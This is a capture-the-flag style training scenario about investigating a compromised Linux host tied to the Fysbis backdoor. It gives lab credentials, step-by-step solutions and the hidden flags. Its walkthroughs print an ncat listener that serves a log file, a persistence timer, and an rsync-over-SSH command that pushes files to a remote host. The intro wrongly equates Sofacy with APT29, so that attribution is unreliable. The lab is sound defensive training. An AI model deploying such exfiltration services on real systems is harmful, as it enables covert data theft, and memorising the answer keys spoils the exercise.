### Scenario: Sofacy Fysbis Backdoor Investigation

#### INFO_LEVEL
The Sofacy group, also known as APT29, is a sophisticated cyber espionage group believed to be operating out of Russia. They are known for targeting government agencies, diplomatic organizations, and research institutions. One of their tools is the Fysbis backdoor, a modular Linux trojan/backdoor that implements plug-in and controller modules as distinct classes. It includes both 32-bit and 64-bit versions of ELF binaries and can install itself with or without root privileges.

In this scenario, you will investigate a compromised Linux host that appears to be communicating with a command and control (C2) server. Your goal is to identify the suspicious activities, understand the backdoor's behavior, and take appropriate defensive measures.

#### ACCESS_LEVEL
You have SSH access to the target host with the following credentials:
- Username: cyrano
- Password: cyrano

You can connect to the target host using the following command:
```bash
ssh cyrano@target
```

#### TRAINING_LEVEL
1. **Task Description**
   An unfamiliar network service appears to be involved in unauthorized communication with an external system. Investigate the service and determine the network port associated with this communication.

2. **Step-by-Step Solution**
   - First, list all running services to identify any suspicious ones:
     ```bash
     systemctl list-units --type=service --state=running
     ```
   - Look for any unfamiliar or suspicious service names. In this case, you might notice a service named `ksysdefd.service`.
   - To investigate this service further, use the following command to display its configuration:
     ```bash
     systemctl cat ksysdefd.service
     ```
   - In the service configuration, look for the `ExecStart` line, which specifies the command launched by the service. The port number is provided as an argument to the command.
   - The `ExecStart` line might look something like this:
     ```bash
     ExecStart=/bin/sh -c '/usr/bin/ncat -lk 80 -c "cat /var/log/local-inventory/inventory.log" >> /var/log/lab-checkin.log 2>&1'
     ```
   - From this line, you can see that the service is listening on port `80`.
   - The hidden flag is the port number: `80`.

3. **Hidden Flag**
   `80`

4. **Hints**
   - Hint 1: Use `systemctl list-units --type=service --state=running` to list all running services and look for any suspicious ones.
   - Hint 2: Investigate the suspicious service by using `systemctl cat <service>` to display its configuration.
   - Hint 3: In the service configuration, look for the `ExecStart` line, which specifies the command launched by the service. The port number is provided as an argument to the command.

---

1. **Task Description**
   Investigators suspect that the suspicious data collection service, identified previously, automatically resumes after the system starts and continues to execute periodically. Determine which system component is responsible for scheduling this activity.

2. **Step-by-Step Solution**
   - First, list all timers to identify any suspicious ones:
     ```bash
     systemctl list-timers --all
     ```
   - Look for any unfamiliar or suspicious timer names. In this case, you might notice a timer named `local-inventory.timer`.
   - To investigate this timer further, use the following command to display its configuration:
     ```bash
     systemctl cat local-inventory.timer
     ```
   - In the timer configuration, look for the `OnUnitActiveSec` line, which specifies the interval at which the timer activates the associated service.
   - The `OnUnitActiveSec` line might look something like this:
     ```bash
     OnUnitActiveSec=1h
     ```
   - From this line, you can see that the timer activates the associated service every hour.
   - The hidden flag is the timer name: `local-inventory.timer`.

3. **Hidden Flag**
   `local-inventory.timer`

4. **Hints**
   - Hint 1: Use `systemctl list-timers --all` to list all timers and look for any suspicious ones.
   - Hint 2: Investigate the suspicious timer by using `systemctl cat <timer>` to display its configuration.
   - Hint 3: In the timer configuration, look for the `OnUnitActiveSec` line, which specifies the interval at which the timer activates the associated service.

---

1. **Task Description**
   Unusual file synchronization activity has been detected between systems in the environment. Investigate the compromised host to identify the component responsible for transferring files to another host.

2. **Step-by-Step Solution**
   - First, list all running services to identify any suspicious ones:
     ```bash
     systemctl list-units --type=service --all
     ```
   - Look for any unfamiliar or suspicious service names. In this case, you might notice a service named `payload-transfer.service`.
   - To investigate this service further, use the following command to display its configuration:
     ```bash
     systemctl cat payload-transfer.service
     ```
   - In the service configuration, look for the `ExecStart` line, which specifies the command launched by the service. This command is responsible for transferring files to another host.
   - The `ExecStart` line might look something like this:
     ```bash
     ExecStart=/usr/local/bin/payload-transfer.sh
     ```
   - To understand the behavior of the `payload-transfer.sh` script, you can examine its contents:
     ```bash
     cat /usr/local/bin/payload-transfer.sh
     ```
   - The script might contain commands that use `rsync` to transfer files to another host, such as:
     ```bash
     rsync -az --timeout=10 -e "ssh -o BatchMode=yes -o StrictHostKeyChecking=no" "${SOURCE_DIR}/" "${NEXT_USER}@${NEXT_HOST}:${NEXT_PATH}" >> "$LOG_FILE" 2>&1 || true
     ```
   - From this line, you can see that the service is responsible for transferring files to another host using `rsync` over SSH.
   - The hidden flag is the service name: `payload-transfer.service`.

3. **Hidden Flag**
   `payload-transfer.service`

4. **Hints**
   - Hint 1: Use `systemctl list-units --type=service --all` to list all services and look for any suspicious ones.
   - Hint 2: Investigate the suspicious service by using `systemctl cat <service>` to display its configuration.
   - Hint 3: Examine the contents of the script specified in the `ExecStart` line to understand its behavior and confirm that it is responsible for transferring files to another host.